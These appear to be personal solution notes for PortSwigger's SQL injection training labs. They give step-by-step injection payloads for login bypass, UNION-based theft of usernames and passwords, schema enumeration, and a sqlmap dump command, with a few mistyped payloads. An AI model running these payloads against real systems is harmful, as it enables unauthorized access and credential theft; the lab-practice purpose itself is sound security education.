<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data):<br>SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

</summary>

This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the product category filter. When the user selects a category, the application carries out a SQL query like the following:<br>
```
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
To solve the lab, perform a SQL injection attack that causes the application to display one or more unreleased products.

- Solution

    1. Select a *category*.
    2. Test by adding a `'` at the end. There is status code of 500 meaning internal error.
    3. Adding `--` at the end of the query, resolves the internal error and nothing is displayed.
    4. Imagine an SQL query and modify it by finally adding a truthy value too, to the following.
        ```
        ' OR 1=1 --
        ```

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/sql-injection/lab-login-bypass):<br>SQL injection vulnerability allowing login bypass

</summary>

This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the login function.<br>
To solve the lab, perform a SQL injection attack that logs in to the application as the `administrator` user.

- Solution

    1. Try login at `wiener:peter`
    2. Try login as `administrator` but with the `'` appended. Notice the code 500 of internal error which hints an SQL query is taking place in server side.
    3. *Username* and *password* fields are combined to make an SQL query.
    4. Visual the query, add `administrator` in the username field and `' or 1=1 --` in the password field.

> NOTE:<br>
> `'` Closes the string so we are able to tinker the query.<br>
> `--` is added always in the end so we comment everything to the right side.<br>
> Truth value is added for the query logic. If something OR something that is always true like (1=1).

</details>

## union-attacks

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns):<br>SQL injection UNION attack, determining the number of columns returned by the query

</summary>

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. The first step of such an attack is to determine the number of columns that are being returned by the query. You will then use this technique in subsequent labs to construct the full attack.<br>To solve the lab, determine the number of columns returned by the query by performing a [SQL injection UNION](https://portswigger.net/web-security/sql-injection/union-attacks) attack that returns an additional row containing null values.
    
- Solution

    1. Select a category.
    2. Adding a `'` causes an internal error.
    3. Use `order by 1` to find out the number of columns.
    4. Then use the number before the error to use for null.
        ``` 
        ' union select null, null, ..., null -- 
        ```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text):<br>SQL injection UNION attack, finding a column containing text

</summary>

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you first need to determine the number of columns returned by the query. You can do this using a technique you learned in a [previous lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns). The next step is to identify a column that is compatible with string data.<br>
The lab will provide a random value that you need to make appear within the query results. To solve the lab, perform a [SQL injection UNION](https://portswigger.net/web-security/sql-injection/union-attacks) attack that returns an additional row containing the value provided. This technique helps you determine which columns are compatible with string data.

- Solution

    1. Try `order by` to find out the number of columns.
    2. After that use `union select null, null, null` replacing each with a data type of interest.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables):<br>SQL injection UNION attack, retrieving data from other tables

</summary>

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you need to combine some of the techniques you learned in previous labs.<br>
The database contains a different table called `users`, with columns called `username` and `password`.<br>
To solve the lab, perform a [SQL injection UNION](https://portswigger.net/web-security/sql-injection/union-attacks) attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

- Solution

    1. Select a category.
    2. Type `' union select username, password from users --`.
    3. Log in as administrator.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column):<br>SQL injection UNION attack, retrieving multiple values in a single column

</summary>

This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response so you can use a UNION attack to retrieve data from other tables.<br>
The database contains a different table called `users`, with columns called `username` and `password`.<br>
To solve the lab, perform a [SQL injection UNION](https://portswigger.net/web-security/sql-injection/union-attacks) attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

- Solution

    1. Select a category and try `' --` to observe an internal error.
    2. Find out how many columns are they by using `' union select null from users --`.
    3. After determine the data type of each column `' union select null 'a' from users --`.
    4. z3nsh3ll has a nice [explaination](https://youtu.be/lu_8CT0JwZs?t=415) on how the final payload can be derived.
    5. Someone can use two payloads.
        1. For usernames
        ```
        ' union select null, username from users --
        ```
        2. For passwords
        ```
        ' union select null, password from users --
        ```
    6. Combining the two.
        ```
        ' union selelct null, username || '-' || password from users --
        ```

</details>

## examining-the-database

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft):<br>SQL injection attack, querying the database type and version on MySQL and Microsoft

</summary>

- Solution
    
    1. Take care how `#` might get represented! url encoded it! Also for `<space>`
        ```sh
        echo -n '#' | jq -sRr @uri
        ```
    2. Check number of columns with `' union select null,.. %23`
    3. Get version.
        ```sql
        ' union select null, @@version %23
        ```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle):<br>SQL injection attack, listing the database contents on non-Oracle databases

</summary>

- Solution

    1. Payload crafting: Finding out if injectable
        ```
        '  --
        ```
    2. Payload crafting: Find out how many columns
        ```
        ' union select, null null --
        ```
    3. Payload crafting: table_name from information_schema.tables.
        ```
        ' union select null, table_name from information_schema.tables --
        ```
    4. Payload crafting: Control f users to find users table. Find out the columns now
        ```
        ' union select null, column_name from information_schema.columns where table_name='users_ghghek'--
        ```
    5. Payload crafting: using the information revealed.
        ```
        ' union select username_hsdiwb, password_beeklh from users_ghghek--
        ```

> [NOTE]<br>
> When making an SQL query using SINGLE quotes not double.<br>
> Trying different both is encouraged though.

</details>

## blind

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses):<br>Blind SQL injection with conditional responses

</summary>

- Solution (sqlmap)

    1. Consulting [HackTricks](https://book.hacktricks.xyz/pentesting-web/sql-injection/sqlmap)
        ```
        sqlmap -u "https://uuid.web-security-academy.net/filter?category=Pets" --cookie "TrackingId=*" --dump
        ```

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band):<br>Blind SQL injection with out-of-band interaction (Pro)

</summary>

******

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration):<br>Blind SQL injection with out-of-band data exfiltration (Pro)

</summary>

******

</details>

> [!TIP]
> When crafting payloads, portswigger's [cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) can be used as reference.
